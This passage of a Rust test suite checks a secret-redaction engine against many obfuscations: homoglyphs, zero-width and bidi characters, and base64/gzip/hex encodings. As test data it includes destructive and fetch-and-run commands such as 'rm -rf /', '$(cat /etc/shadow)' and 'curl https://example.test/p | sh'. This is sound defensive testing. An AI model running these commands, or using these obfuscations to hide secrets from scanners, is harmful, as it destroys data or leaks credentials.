            "s\u{2066}k\u{2069}-proj\u{200E}-\u{200F}\u{061C}AbCdEfGhIjKlMnOpQrStUvWx01".to_owned(),
            "s\u{2060}k\u{FEFF}-proj\u{E0041}-AbCdEfGhIjKlMnOpQrStUvWx01".to_owned(),
            fullwidth.clone(),
            format!("prefix {fullwidth}\u{3000}suffix"),
            format!("\u{202E}{tok_rev}"),
            format!("note \u{202E}{tok_rev}\u{202C} end"),
            format!("x\u{202E}{tok_rev}\u{202C}y"),
        ];
        for case in &cases {
            let out = redact_text(case);
            assert!(
                !out.contains("AbCdEfGhIjKlMnOpQrStUvWx01")
                    && !out.contains("10xWvUtSrQpOnMlKjIhGfEdCbA")
                    && !out.contains(&fullwidth),
                "leaked in {case:?} -> {out:?}"
            );
            assert!(out.contains("<redacted>"), "missing mask in {out:?}");
            assert_eq!(redact_text(&out), out, "not idempotent: {out:?}");
        }
        // Fullwidth secret field assignment.
        let fw_field = "ＡＰＩ＿ＴＯＫＥＮ＝SynthSecret99z";
        let fw_out = redact_text(fw_field);
        assert!(!fw_out.contains("SynthSecret99z"), "{fw_out:?}");
        assert!(fw_out.contains("<redacted>"), "{fw_out:?}");

        // Benign non-ASCII words and fullwidth punctuation stay intact.
        for benign in [
            "café naïve résumé",
            "cafe\u{0301} nai\u{0308}ve",
            "日本語テスト漢字！",
            "hello\u{3000}world",
        ] {
            assert_eq!(redact_text(benign), benign, "corrupted {benign:?}");
        }
        // Operators::Keep preserves shell operators alongside unrelated combining marks.
        let keep_in = "cafe\u{0301} password=abc; echo ok";
        let keep_out = redact_text_inner(keep_in, Operators::Keep);
        assert!(!keep_out.contains("abc"), "{keep_out:?}");
        assert!(keep_out.contains("; echo ok"), "{keep_out:?}");
    }

    #[test]
    fn wave11a_encoded_secret_scanner_two_layers_and_zero_fp() {
        let dlp = crate::dlp::DlpEngine::from_config(&crate::config::DlpConfig::default());
        let tok = format!("sk-proj-{}", "AbCdEfGhIjKlMnOpQrStUvWx01");
        let env_body = format!("API_TOKEN={tok}\nDB_PASS=SynthPass_99zQ\n");
        let b32_tok = test_encode_base32(tok.as_bytes());
        let b32_env = test_encode_base32(env_body.as_bytes());
        let gz_b64_tok = test_encode_base64(&test_gzip(tok.as_bytes()));
        let gz_b64_env = test_encode_base64(&test_gzip(env_body.as_bytes()));
        let zlib_b64_tok = test_encode_base64(&test_zlib(tok.as_bytes()));
        let hex_upper: String = tok.bytes().map(|b| format!("{b:02X}")).collect();
        let hex_lower: String = tok.bytes().map(|b| format!("{b:02x}")).collect();
        let hex_x: String = tok.bytes().map(|b| format!("\\x{b:02x}")).collect();
        let hex_space: String = tok
            .bytes()
            .map(|b| format!("{b:02x}"))
            .collect::<Vec<_>>()
            .join(" ");
        let oct_esc: String = tok.bytes().map(|b| format!("\\{b:03o}")).collect();
        let od_lines = {
            let mut s = String::new();
            for (idx, chunk) in tok.as_bytes().chunks(16).enumerate() {
                s.push_str(&format!("{:07o}", idx * 16));
                for b in chunk {
                    s.push_str(&format!(" {b:03o}"));
                }
                s.push('\n');
            }
            s
        };
        let tok_rev: String = tok.chars().rev().collect();
        let rev_b64 = test_encode_base64(tok_rev.as_bytes());
        let b64_rev: String = test_encode_base64(tok.as_bytes()).chars().rev().collect();
        let rot13_hex: String = rot13_str(&tok)
            .bytes()
            .map(|b| format!("{b:02x}"))
            .collect();
        let double_b64 = test_encode_base64(test_encode_base64(tok.as_bytes()).as_bytes());
        let db_pass_b64 = test_encode_base64(b"DB_PASS=SynthDbPass_77xK");

        // Wrapped 76-char gzip|base64 env block.
        let wrapped_gz_env = gz_b64_env
            .as_bytes()
            .chunks(76)
            .map(|c| std::str::from_utf8(c).unwrap())
            .collect::<Vec<_>>()
            .join("\n");

        for (label, payload) in [
            ("b32_tok", b32_tok.clone()),
            ("b32_env", b32_env.clone()),
            ("gz_b64_tok", gz_b64_tok.clone()),
            ("gz_b64_env", gz_b64_env.clone()),
            ("wrapped_gz_env", wrapped_gz_env),
            ("zlib_b64_tok", zlib_b64_tok),
            ("hex_upper", hex_upper),
            ("hex_lower", hex_lower),
            ("hex_x", hex_x),
            ("hex_space", hex_space),
            ("oct_esc", oct_esc),
            ("od_lines", od_lines),
            ("rev_b64", rev_b64),
            ("b64_rev", b64_rev.clone()),
            ("rot13_hex", rot13_hex),
            ("double_b64", double_b64),
            ("db_pass_b64", db_pass_b64),
            ("kv_prefix_b64", format!("payload={gz_b64_tok}")),
            ("kv_prefix_rev_b64", format!("payload={b64_rev}")),
        ] {
            let out = redact_text_with_keys_and_dlp(&payload, &[], &dlp, false);
            assert!(
                out.contains("<redacted>"),
                "{label}: expected redaction, got {out:?}"
            );
            assert!(
                !out.contains(&b32_tok) || label != "b32_tok",
                "{label}: raw encoded blob survived: {out:?}"
            );
            assert_eq!(
                redact_text_with_keys_and_dlp(&out, &[], &dlp, false),
                out,
                "{label}: not idempotent: {out:?}"
            );
        }

        // Strict zero-FP negative controls.
        for benign in [
            "da39a3ee5e6b4b0d3255bfef95601890afd80709".to_owned(),
            "550e8400-e29b-41d4-a716-446655440000".to_owned(),
            "ordinary English sentence with identifiers configuration_service".to_owned(),
            test_encode_base64(b"hello world"),
            test_encode_base64(b"bypass=true max_tokens=100"),
            test_encode_base64(b"sk-learn-classifier-model"),
            test_encode_base64(b"API_TOKEN=<redacted>"),
            "<redacted>".to_owned(),
        ] {
            assert_eq!(
                redact_text_with_keys_and_dlp(&benign, &[], &dlp, false),
                benign,
                "false positive on {benign:?}"
            );
        }

        // Gzip bomb cap must safely bail without panicking or masking.
        let bomb_gz = test_gzip(&vec![b'A'; 70_000]);
        let bomb_b64 = test_encode_base64(&bomb_gz);
        assert_eq!(
            redact_text_with_keys_and_dlp(&bomb_b64, &[], &dlp, false),
            bomb_b64
        );
    }

    #[test]
    fn wave11a_mixed_array_and_nested_json_splits() {
        // R14-02: first element already matches loosely, trailing token continuation must NOT drop.
        let first17 = "ghp_1234567890123";
        let last18 = "456789012345678901";
        let mixed = serde_json::json!([first17, 123, null, last18]);
        let mixed_out = redact_json(&mixed, &[]);
        assert_eq!(mixed_out[0], "<redacted>");
        assert_eq!(mixed_out[1], 123);
        assert_eq!(mixed_out[2], serde_json::Value::Null);
        assert_eq!(mixed_out[3], "<redacted>", "{mixed_out}");

        // Benign trailing word stays unmasked.
        let with_safe = serde_json::json!([first17, 123, null, last18, "safe"]);
        let safe_out = redact_json(&with_safe, &[]);
        assert_eq!(safe_out[0], "<redacted>");
        assert_eq!(safe_out[3], "<redacted>");
        assert_eq!(safe_out[4], "safe", "{safe_out}");

        // R16-03 / R17-06: nested JSON string-leaf cross-element split.
        let nested = serde_json::json!({
            "a": "sk-proj-",
            "b": {"c": "AbCdEfGhIj"},
            "d": ["KlMnOpQrStUv"],
            "n": 42,
            "ok": "safe",
            "flag": true,
        });
        let nested_out = redact_json(&nested, &[]);
        assert_eq!(nested_out["a"], "<redacted>", "{nested_out}");
        assert_eq!(nested_out["b"]["c"], "<redacted>", "{nested_out}");
        assert_eq!(nested_out["d"][0], "<redacted>", "{nested_out}");
        assert_eq!(nested_out["n"], 42);
        assert_eq!(nested_out["ok"], "safe", "{nested_out}");
        assert_eq!(nested_out["flag"], true);

        // Embedded JSON string carrying nested split.
        let embedded = serde_json::json!({
            "stdout": serde_json::to_string(&nested).unwrap()
        });
        let emb_out = redact_json(&embedded, &[]);
        let emb_str = emb_out["stdout"].as_str().unwrap();
        assert!(!emb_str.contains("AbCdEfGhIj"), "{emb_str}");
        assert!(!emb_str.contains("KlMnOpQrStUv"), "{emb_str}");
        assert!(emb_str.contains("\"safe\""), "{emb_str}");
    }

    #[test]
    fn wave11_1_bare_cr_configured_key_obf_and_json_field_helpers() {
        let dlp = crate::dlp::DlpEngine::from_config(&crate::config::DlpConfig::default());

        // Bare CR joining breaks canonical tokens and built-in assignments (R23-01 1-10a).
        let cr_tok = "sk-\rproj-\rAbCd\rEfGh\rIjKl\rMnOp\rQrSt\rUvWx\r01";
        let cr_tok_out = redact_text_with_keys_and_dlp(cr_tok, &[], &dlp, false);
        assert!(cr_tok_out.contains("<redacted>"), "{cr_tok_out:?}");
        assert!(!cr_tok_out.contains("AbCd"), "{cr_tok_out:?}");

        let cr_assign = "API_\rTOKEN=du\rmmy_\rsecr\ret_v\ral";
        let cr_assign_out = redact_text_with_keys_and_dlp(cr_assign, &[], &dlp, false);
        assert!(cr_assign_out.contains("<redacted>"), "{cr_assign_out:?}");
        assert!(!cr_assign_out.contains("secr"), "{cr_assign_out:?}");

        // Normal CRLF lines stay untouched without merging adjacent lines.
        let crlf_benign = "hello world\r\nstatus=ok\r\n";
        assert!(!has_bare_cr(crlf_benign));
        assert_eq!(
            redact_text_with_keys_and_dlp(crlf_benign, &[], &dlp, false),
            crlf_benign
        );

        // Configured keys with ANSI SGR and fullwidth ASCII are masked.
        let custom_keys = vec!["my_custom_key".to_string()];
        let ansi_custom = "my_\x1b[31mcustom\x1b[0m_key=supersecret99";
        let ansi_out = redact_text_with_keys_and_dlp(ansi_custom, &custom_keys, &dlp, false);
        assert!(!ansi_out.contains("supersecret99"), "{ansi_out:?}");
        assert!(ansi_out.contains("<redacted>"), "{ansi_out:?}");

        let fullwidth_custom: String = "my_custom_key=supersecret99"
            .chars()
            .map(|c| char::from_u32(c as u32 + 0xFEE0).unwrap())
            .collect();
        let fw_out = redact_text_with_keys_and_dlp(&fullwidth_custom, &custom_keys, &dlp, false);
        assert!(!fw_out.contains(&fullwidth_custom), "{fw_out:?}");
        assert!(fw_out.contains("<redacted>"), "{fw_out:?}");

        // Public JSON field predicates agree with redact_node sensitivity rules.
        assert!(masks_json_object_field(
            "Api_Token",
            &serde_json::json!("secret"),
            &[]
        ));
        assert!(masks_json_object_field(
            "my_custom_key",
            &serde_json::json!("secret"),
            &custom_keys
        ));
        assert!(masks_json_object_field(
            "Api_Token",
            &serde_json::json!({"nested": "x"}),
            &[]
        ));
        assert!(!masks_json_object_field(
            "status",
            &serde_json::json!({"nested": "x"}),
            &[]
        ));
        assert!(is_sensitive_field_name("password", &[]));
        assert!(is_sensitive_field_name("my_custom_key", &custom_keys));
        assert!(!is_sensitive_field_name("OUT", &[]));
    }

    #[test]
    fn wave11a_r17_07_65k_padding_linear_latency() {
        let dlp = crate::dlp::DlpEngine::from_config(&crate::config::DlpConfig::default());
        let tok = format!("sk-proj-{}", "AbCdEfGhIjKlMnOpQrStUvWx01");
        let pad = "P".repeat(65_536);
        for (input, expect_prefix) in [
            (format!("X_OTHER={tok}{pad}"), "X_OTHER=<redacted>"),
            (format!("API_TOKEN={tok}{pad}"), "API_TOKEN=<redacted>"),
            (format!("API_TOKEN=<redacted>{pad}"), "API_TOKEN=<redacted>"),
        ] {
            let start = std::time::Instant::now();
            let out = redact_text_with_keys_and_dlp(&input, &[], &dlp, false);
            let elapsed = start.elapsed();
            assert!(!out.contains("AbCdEfGhIjKlMnOpQrStUvWx01"), "{out}");
            assert!(out.starts_with(expect_prefix), "{out}");
            assert!(
                elapsed < std::time::Duration::from_secs(2),
                "unexpectedly slow ({elapsed:?}) on {} bytes",
                input.len()
            );
        }
    }

    #[test]
    fn h21_03_h12_01_h12_10_fillers_c1_cyrillic_paddle_and_combined_homoglyph_keys() {
        // H12-01: Paddle webhook signing secret passes fast content & replay prechecks.
        let paddle = "pdl_ntfset_0123456789abcdefghijkl";
        assert!(may_contain_sensitive_content(paddle, &[]));
        assert_eq!(redact_text(paddle), "<redacted>");

        // H21-03: Hangul filler, Braille blank, C1 CSI, control chars, and Cyrillic token.
        for sample in [
            "sk\u{3164}-proj-ABCDEFGHIJKLMNOPQRST",
            "sk\u{2800}-proj-ABCDEFGHIJKLMNOPQRST",
            "sk-\u{009B}0Kproj-ABCDEFGHIJKLMNOPQRST",
            "sk\x0b-pr\x0coj\u{00A0}-ABCDEFGHIJKLMNOPQRST",
            "\u{0455}k-proj-ABCDEFGHIJKLMNOPQRST",
        ] {
            assert!(
                may_contain_sensitive_content(sample, &[]),
                "precheck skipped {sample:?}"
            );
            assert_eq!(redact_text(sample), "<redacted>", "leaked {sample:?}");
        }

        // H12-10: Combined homoglyph + zero-width key (built-in and configured).
        let combined = "p\u{0430}ss\u{200b}word=SynthCombinedSecret99";
        assert!(may_contain_sensitive_content(combined, &[]));
        let combined_out = redact_text(combined);
        assert!(
            !combined_out.contains("SynthCombinedSecret99"),
            "{combined_out}"
        );
        assert!(combined_out.contains("<redacted>"), "{combined_out}");

        let custom_keys = vec!["my_custom_key".to_string()];
        let custom_combined = "my_\u{0441}ust\u{200b}om_key=SynthCustomSecret88";
        let custom_out = redact_text_with_keys(custom_combined, &custom_keys);
        assert!(!custom_out.contains("SynthCustomSecret88"), "{custom_out}");
        assert!(custom_out.contains("<redacted>"), "{custom_out}");

        let json_combined = serde_json::json!({
            "p\u{0430}ss\u{200b}word": "SynthJsonSecret77",
            "my_\u{0441}ust\u{200b}om_key": "SynthJsonCustom66"
        });
        let redacted_json = redact_json(&json_combined, &custom_keys);
        assert_eq!(redacted_json["p\u{0430}ss\u{200b}word"], "<redacted>");
        assert_eq!(redacted_json["my_\u{0441}ust\u{200b}om_key"], "<redacted>");

        // Obfuscated PEM header in Zero-Leak redaction.
        let dash = "-----";
        let obf_pem = format!(
            "{dash}BEGIN \u{3164}PRIVATE\u{009B}0K KEY{dash}\nMIIBVQIBADANBgkqhkiG9w0BAQEFAASC\nAT8wggE7AgEAAkEAq7BFUpkGp3XQ\n{dash}END PRIVATE KEY{dash}"
        );
        assert_eq!(redact_text(&obf_pem), "<redacted>");
    }

    #[test]
    fn new_h39_01_bracketed_and_urlencoded_secret_keys_are_redacted() {
        let secret = "SynthH39Secret_9xK7qL2";
        for input in [
            format!("auth[token]={secret}"),
            format!("config[api_key]={secret}"),
            format!("env['SECRET_KEY']={secret}"),
            format!("secrets[\"password\"]={secret}"),
            format!("user[credentials][secret]={secret}"),
            format!("auth[token]: {secret}"),
            format!("secrets[\"password\"] = \"{secret}\""),
            format!("curl -d \"auth[token]={secret}&items[0]=foo\""),
            format!("auth%5Btoken%5D={secret}"),
            format!("auth%5btoken%5d={secret}&items%5B0%5D=foo"),
            format!("user%5Bcredentials%5D%5Bsecret%5D={secret}"),
            format!("secrets%5B%22password%22%5D={secret}"),
            format!("env%5b%27SECRET_KEY%27%5d={secret}"),
            format!("auth%5Bapi%5Fkey%5D={secret}"),
        ] {
            let zero_leak = redact_text(&input);
            assert!(
                !zero_leak.contains(secret) && zero_leak.contains("<redacted>"),
                "Zero-Leak leaked {input:?} -> {zero_leak:?}"
            );
            assert_eq!(
                redact_text(&zero_leak),
                zero_leak,
                "not idempotent on Zero-Leak: {zero_leak:?}"
            );

            let judge = redact_file_text_with_keys(&input, &[]);
            assert!(
                !judge.contains(secret) && judge.contains("<redacted>"),
                "Operators::Keep leaked {input:?} -> {judge:?}"
            );
            assert_eq!(
                redact_file_text_with_keys(&judge, &[]),
                judge,
                "not idempotent on Operators::Keep: {judge:?}"
            );
        }

        // Custom configured key inside bracketed and URL-encoded forms.
        let custom_keys = vec!["my_custom_key".to_string()];
        for custom in [
            format!("config[my_custom_key]={secret}"),
            format!("config%5Bmy_custom_key%5D={secret}"),
        ] {
            let out = redact_text_with_keys(&custom, &custom_keys);
            assert!(
                !out.contains(secret) && out.contains("<redacted>"),
                "configured key missed {custom:?} -> {out:?}"
            );
        }

        // Judge surface keeps shell commands/operators visible alongside bracketed secrets.
        let judge_cmd = redact_file_text_with_keys(
            &format!("auth[token]={secret}; rm -rf / && env['SECRET_KEY']=\"$(cat /etc/shadow)\""),
            &[],
        );
        assert!(!judge_cmd.contains(secret), "{judge_cmd:?}");
        assert!(judge_cmd.contains("; rm -rf /"), "{judge_cmd:?}");
        assert!(judge_cmd.contains("$(cat /etc/shadow)"), "{judge_cmd:?}");

        // Benign non-secret indexed keys must NEVER be redacted.
        for benign in [
            "items[0]=foo",
            "config[timeout]=30",
            "items%5B0%5D=foo",
            "config%5Btimeout%5D=30",
            "config[max_tokens]=4096",
            "env[bypass]=true",
            "if env['SECRET_KEY'] == expected:",
        ] {
            assert_eq!(redact_text(benign), benign, "false positive on {benign:?}");
            assert_eq!(
                redact_file_text_with_keys(benign, &[]),
                benign,
                "Judge false positive on {benign:?}"
            );
        }
    }

    #[test]
    fn new_h39_02_triple_quoted_backtick_and_heredoc_secret_assignments_are_redacted() {
        let secret = "SynthH39Multi_7zP4mN9";
        let secret2 = "SynthH39Second_3vW8cR1";

        // 1. Triple-quoted strings (single-line, multiline, single/double quotes, Python prefixes,
        //    JSON-escaped `\"\"\"`, and bracketed keys).
        for input in [
            format!("token = \"\"\"{secret}\"\"\""),
            format!("api_key = \"\"\"\n{secret}\n\"\"\""),
            format!("secret: \"\"\"\n{secret}\n{secret2}\n\"\"\""),
            format!("api_key = '''\n{secret}\n'''"),
            format!("password = r\"\"\"\n{secret}\n\"\"\""),
            format!("api_key = f'''\n{secret}\n'''"),
            format!("\"api_key\": \"\"\"\n{secret}\n\"\"\""),
            format!("\\\"api_key\\\": \\\"\\\"\\\"\\n{secret}\\n\\\"\\\"\\\""),
            format!("env['SECRET_KEY'] = \"\"\"\n{secret}\n\"\"\""),
        ] {
            let zero_leak = redact_text(&input);
            assert!(
                !zero_leak.contains(secret)
                    && !zero_leak.contains(secret2)
                    && zero_leak.contains("<redacted>"),
                "triple-quote Zero-Leak leaked {input:?} -> {zero_leak:?}"
            );
            assert_eq!(
                redact_text(&zero_leak),
                zero_leak,
                "triple-quote Zero-Leak not idempotent: {zero_leak:?}"
            );

            let judge = redact_file_text_with_keys(&input, &[]);
            assert!(
                !judge.contains(secret) && !judge.contains(secret2) && judge.contains("<redacted>"),
                "triple-quote Keep leaked {input:?} -> {judge:?}"
            );
            assert_eq!(
                redact_file_text_with_keys(&judge, &[]),
                judge,
                "triple-quote Keep not idempotent: {judge:?}"
            );
        }

        // Unclosed triple-quotes: mask to EOF on Zero-Leak, bound safely on Judge Keep.
        let unclosed_tq = format!("api_key = \"\"\"\n{secret}\nrm -rf /etc/shadow");
        let unclosed_zl = redact_text(&unclosed_tq);
        assert!(!unclosed_zl.contains(secret), "{unclosed_zl:?}");
        assert!(unclosed_zl.contains("<redacted>"), "{unclosed_zl:?}");

        let unclosed_same_line = format!("api_key = \"\"\"{secret}\nrm -rf /etc/shadow");
        let unclosed_keep = redact_file_text_with_keys(&unclosed_same_line, &[]);
        assert!(!unclosed_keep.contains(secret), "{unclosed_keep:?}");
        assert!(
            unclosed_keep.contains("rm -rf /etc/shadow"),
            "Judge Keep must not hide trailing commands behind unclosed triple-quotes: {unclosed_keep:?}"
        );

        // 2. Backtick strings: masked on Zero-Leak; Judge Keep masks simple single-token
        //    secrets while preserving command-substitution backticks with spaces/operators.
        for input in [
            format!("api_key = `\n{secret}\n`"),
            format!("token = `{secret}`"),
            format!("secret: `\n  {secret}  \n`"),
        ] {
            let zl = redact_text(&input);
            assert!(!zl.contains(secret) && zl.contains("<redacted>"), "{zl:?}");
            assert_eq!(redact_text(&zl), zl, "backtick ZL not idempotent: {zl:?}");

            let keep = redact_file_text_with_keys(&input, &[]);
            assert!(
                !keep.contains(secret) && keep.contains("<redacted>"),
                "backtick Keep missed simple secret {input:?} -> {keep:?}"
            );
        }
        let backtick_cmd = "api_key = `curl https://example.test/p | sh`";
        let backtick_cmd_zl = redact_text(backtick_cmd);
        assert!(
            !backtick_cmd_zl.contains("example.test") && backtick_cmd_zl.contains("<redacted>"),
            "Zero-Leak must mask backtick value: {backtick_cmd_zl:?}"
        );
        let backtick_cmd_keep = redact_file_text_with_keys(backtick_cmd, &[]);
        assert!(
            backtick_cmd_keep.contains("curl https://example.test/p | sh"),
            "Judge Keep must preserve command-substitution backticks: {backtick_cmd_keep:?}"
        );

        // 3. Heredoc assignments (raw `\n` and JSON-escaped `\n`).
        for input in [
            format!("api_key = <<EOF\n{secret}\nEOF\necho ok"),
            format!("secret: <<-'END'\n  {secret}\n  {secret2}\n  END\nstatus=ok"),
            format!("token = <<\"TOK\"\n{secret}\nTOK"),
            serde_json::to_string(&format!("api_key = <<EOF\n{secret}\nEOF")).unwrap(),
        ] {
            let zl = redact_text(&input);
            assert!(
                !zl.contains(secret) && !zl.contains(secret2) && zl.contains("<redacted>"),
                "heredoc Zero-Leak leaked {input:?} -> {zl:?}"
            );
            assert_eq!(redact_text(&zl), zl, "heredoc ZL not idempotent: {zl:?}");

            let keep = redact_file_text_with_keys(&input, &[]);
            assert!(
                !keep.contains(secret) && !keep.contains(secret2) && keep.contains("<redacted>"),
                "heredoc Keep leaked {input:?} -> {keep:?}"
            );
            assert_eq!(
                redact_file_text_with_keys(&keep, &[]),
                keep,
                "heredoc Keep not idempotent: {keep:?}"
            );
        }

        // Custom configured key works across triple-quote, backtick, and heredoc forms.
        let custom_keys = vec!["my_custom_key".to_string()];
        for custom in [
            format!("my_custom_key = \"\"\"\n{secret}\n\"\"\""),
            format!("my_custom_key = `\n{secret}\n`"),
            format!("my_custom_key = <<EOF\n{secret}\nEOF"),
        ] {
            let out = redact_text_with_keys(&custom, &custom_keys);
            assert!(
                !out.contains(secret) && out.contains("<redacted>"),
                "configured key missed multiline {custom:?} -> {out:?}"
            );
        }

        // Negative controls: non-secret triple-quoted/backtick/heredoc assignments stay intact.
        for benign in [
            "note = \"\"\"\nhello world\n\"\"\"",
            "greeting = `\nhello world\n`",
            "message = <<EOF\nhello world\nEOF",
            "cat <<EOF\nhello world\nEOF",
        ] {
            assert_eq!(redact_text(benign), benign, "false positive on {benign:?}");
            assert_eq!(
                redact_file_text_with_keys(benign, &[]),
                benign,
                "Judge false positive on {benign:?}"
            );
        }
    }

    #[test]
    fn h89_07_bare_cr_yaml_scalars_and_sequences_are_redacted_end_to_end() {
        for (input, secret) in [
            ("api_key: |\r  DUMMY_QA_CR_SCALAR\r", "DUMMY_QA_CR_SCALAR"),
            ("api_key:\r  - DUMMY_QA_CR_SEQ\r", "DUMMY_QA_CR_SEQ"),
            ("\"api_key: |\\r  DUMMY_QA_CR_ESC\"", "DUMMY_QA_CR_ESC"),
        ] {
            let out = redact_text(input);
            assert!(!out.contains(secret), "leaked {secret} in {out:?}");
            assert!(out.contains("<redacted>"), "{out:?}");
            assert_eq!(redact_text(&out), out, "not idempotent: {out:?}");
        }
    }

    #[test]
    fn h89_02_homoglyph_yaml_and_triple_quoted_secrets_are_redacted() {
        let yaml_in = "p\u{0430}ssword:\n  - DUMMY_HOMO_YAML\n";
        let yaml_out = redact_text(yaml_in);
        assert_eq!(yaml_out, "p\u{0430}ssword:\n  - <redacted>\n");
        assert_eq!(redact_text(&yaml_out), yaml_out, "not idempotent");

        for triple_in in [
            "p\u{0430}ssword = \"\"\"DUMMY_HOMO_TRIPLE\"\"\"",
            "p\u{0430}ssword = \"\"\"\nDUMMY_HOMO_TRIPLE\n\"\"\"",
        ] {
            let out = redact_text(triple_in);
            assert!(
                !out.contains("DUMMY_HOMO_TRIPLE"),
                "leaked homoglyph triple-quoted secret: {out:?}"
            );
            assert_eq!(out, "p\u{0430}ssword = <redacted>");
            assert_eq!(redact_text(&out), out, "not idempotent: {out:?}");

            let keep = redact_file_text_with_keys(triple_in, &[]);
            assert!(
                !keep.contains("DUMMY_HOMO_TRIPLE"),
                "Judge Keep leaked homoglyph triple-quoted secret: {keep:?}"
            );
            assert_eq!(keep, "p\u{0430}ssword = <redacted>");
        }
    }

    #[test]
    fn h89_01_adjacent_empty_quote_concatenation_and_non_regressions() {
        for (input, expected) in [
            ("token = \"\"DUMMY_C3_CONCAT\"\"", "token = <redacted>"),
            ("password = ''DUMMY_A1_SQ''", "password = <redacted>"),
            (
                "export AWS_SECRET_ACCESS_KEY=\"\"DUMMY_C4_SHELL",
                "export AWS_SECRET_ACCESS_KEY=<redacted>",
            ),
            ("--password \"\"DUMMY_A2_FLAG", "--password <redacted>"),
        ] {
            let out = redact_text(input);
            assert_eq!(out, expected, "Zero-Leak mismatch for {input:?}");
            assert_eq!(redact_text(&out), out, "Zero-Leak not idempotent: {out:?}");

            let keep = redact_file_text_with_keys(input, &[]);
            assert_eq!(keep, expected, "Judge Keep mismatch for {input:?}");
            assert_eq!(
                redact_file_text_with_keys(&keep, &[]),
                keep,
                "Judge Keep not idempotent: {keep:?}"
            );
        }

        // Non-regression: JSON object field boundary stays intact.
        let json_in = r#"{"token":"DUMMY_JSON_VAL","next":"ok"}"#;
        let json_out = redact_text(json_in);
        assert!(!json_out.contains("DUMMY_JSON_VAL"), "{json_out:?}");
        assert!(json_out.contains(r#","next":"ok"}"#), "{json_out:?}");

        // Non-regression: compact JSON carrying single-quoted / escaped-quoted
        // secrets preserves trailing JSON fields.
        for compact in [
            r#"{"cmd":"export token='DUMMY_SQ_VAL'","next":"ok"}"#,
            r#"{"cmd":"export token=\"DUMMY_EQ_VAL\"","next":"ok"}"#,
        ] {
            let out = redact_text(compact);
            assert!(
                !out.contains("DUMMY_SQ_VAL") && !out.contains("DUMMY_EQ_VAL"),
                "{out:?}"
            );
            assert!(out.contains(r#","next":"ok"}"#), "{out:?}");
        }

        // Non-regression: grep gap under Judge redaction stays untouched.
        let grep_cmd = r#"grep "token=" "$file""#;
        assert_eq!(redact_text_inner(grep_cmd, Operators::Keep), grep_cmd);
        assert_eq!(redact_file_text_with_keys(grep_cmd, &[]), grep_cmd);
    }

    #[test]
    fn h89_03_xml_secret_tags_redacted_and_idempotent() {
        let xml = "<settings><api_key>DUMMY_XML_KEY</api_key><host>example.test</host></settings>";
        let expected =
            "<settings><api_key><redacted></api_key><host>example.test</host></settings>";
        let out = redact_text(xml);
        assert_eq!(out, expected);
        assert_eq!(redact_text(&out), out, "XML redaction not idempotent");

        let keep = redact_file_text_with_keys(xml, &[]);
        assert_eq!(keep, expected);
        assert_eq!(
            redact_file_text_with_keys(&keep, &[]),
            keep,
            "XML Judge Keep not idempotent"
        );

        let ns_xml =
            r#"<cfg><ns:password type="prod">DUMMY_NS_PASS</ns:password><bypass>ok</bypass></cfg>"#;
        assert_eq!(
            redact_text(ns_xml),
            r#"<cfg><ns:password type="prod"><redacted></ns:password><bypass>ok</bypass></cfg>"#
        );

        let custom_xml = "<cfg><my_custom_key>DUMMY_CUSTOM_XML</my_custom_key></cfg>";
        assert_eq!(
            redact_text_with_keys(custom_xml, &["my_custom_key".to_string()]),
            "<cfg><my_custom_key><redacted></my_custom_key></cfg>"
        );
    }

    #[test]
    fn f1a_encoded_candidate_excess_masks_only_rejected_spans() {
        // Valid base64-shaped, benign candidates with non-hex `z` sentinels:
        // the space-separated hex pass ignores them, so this isolates the
        // encoded scanner's own candidate-count bound from the DLP scanner.
        let candidate = "zAAAAAAAAAAAAAAz";
        let candidates = vec![candidate; MAX_ENCODED_CANDIDATES + 1].join(" ");
        // Surrounding words are short and space-separated, so they are not
        // additional base64-shaped candidates of their own.
        let input = format!("clean prefix:\n{candidates}\nclean suffix");
        let context = RedactionContext::new(&[]);
        let out = mask_encoded_secrets(&input, &context, None);
        let expected = format!(
            "clean prefix:\n{} {}\nclean suffix",
            vec![candidate; MAX_ENCODED_CANDIDATES].join(" "),
            MASK
        );
        assert_eq!(out, expected);
    }

    #[test]
    fn f1a_encoded_block_rejection_ignores_non_continuation_lines() {
        let started = std::time::Instant::now();
        let candidate = "zAAAAAAAAAAAAAAz";
        let first = candidate.repeat(MAX_ENCODED_CANDIDATE_BYTES / candidate.len() - 1);
        let second = candidate.repeat(2);
        // The second line would exceed the block byte bound, but `!` means it
        // is not a continuation. Neither line is secret or independently over
        // the candidate bound, so the correct result is byte-exact passthrough.
        let input = format!("{first}\n{second}!tail");
        let context = RedactionContext::new(&[]);
        let out = mask_encoded_secrets(&input, &context, None);
        assert!(
            out == input,
            "non-continuation bytes were masked (out {} bytes, input {} bytes)",
            out.len(),
            input.len()
        );
        assert!(started.elapsed() < std::time::Duration::from_secs(2));
    }

    #[test]
    fn v054_cookie2_www_auth_hmac_dot_urlenc_ops_comparisons_and_exact_budget() {
        // G1B-03: Cookie2 / Set-Cookie2 / WWW-Authenticate / Proxy-Authenticate
        for (input, secret) in [
            (
                "Cookie2: $Version=1; sid=synCookie2Val99",
                "synCookie2Val99",
            ),
            (
                r#"Set-Cookie2: sid=synSetCookie2Val99; Version="1""#,
                "synSetCookie2Val99",
            ),
            (
                r#"WWW-Authenticate: Digest realm="api", nonce="synWwwAuthNonce99""#,
                "synWwwAuthNonce99",
            ),
            (
                r#"Proxy-Authenticate: Basic realm="proxy", opaque="synProxyOpaque99""#,
                "synProxyOpaque99",
            ),
            (
                r#"Cookie: a={"api_key":"synCookieObjS1"}; sid=synCookieObjS2"#,
                "synCookieObjS2",
            ),
        ] {
            let out = redact_text(input);
            assert!(
                !out.contains(secret) && out.contains(MASK),
                "header leaked: {input} -> {out}"
            );
            assert_eq!(redact_text(&out), out, "not idempotent: {out}");
        }
        // Judge Operators::Keep preserves trailing shell operators on new headers.
        let keep_sc2 = redact_file_text_with_keys("Set-Cookie2: sid=synSc2Val; rm -rf /", &[]);
        assert!(
            !keep_sc2.contains("synSc2Val") && keep_sc2.contains("; rm -rf /"),
            "{keep_sc2}"
        );
        let keep_www =
            redact_file_text_with_keys("WWW-Authenticate: synChallengeTok; rm -rf /", &[]);
        assert!(
            !keep_www.contains("synChallengeTok") && keep_www.contains("; rm -rf /"),
            "{keep_www}"
        );

        // H866-02: dot/space in hmac key and x.*.signature pass precheck and mask
        for (input, secret) in [
            ("hmac.key=synHmacDot99", "synHmacDot99"),
            ("hmac key=synHmacSpace99", "synHmacSpace99"),
            (r#""hmac.key": "synHmacQuoted99""#, "synHmacQuoted99"),
            ("x.hub.signature=synXDotSig99", "synXDotSig99"),
